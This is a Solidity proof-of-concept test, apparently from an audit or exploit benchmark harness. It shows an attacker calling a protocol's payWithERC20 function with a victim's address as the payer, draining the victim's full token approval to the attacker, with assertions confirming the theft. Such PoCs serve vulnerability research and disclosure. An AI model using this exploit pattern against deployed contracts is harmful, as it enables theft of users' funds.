// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 approvalAmount = 1000e18;
        uint256 agentCost = 100e18;

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), agentCost);

        mockToken.mint(victim, approvalAmount);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.prank(victim);
        mockToken.approve(address(blueprint), approvalAmount);

        uint256 remaining = mockToken.allowance(victim, address(blueprint));
        assertEq(remaining, approvalAmount, "allowance setup");

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), remaining, victim, attacker);

        assertEq(mockToken.balanceOf(victim), 0, "victim drained");
        assertEq(mockToken.balanceOf(attacker), approvalAmount, "attacker gained");
        assertEq(mockToken.allowance(victim, address(blueprint)), 0, "allowance swept");

        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);
    }
}
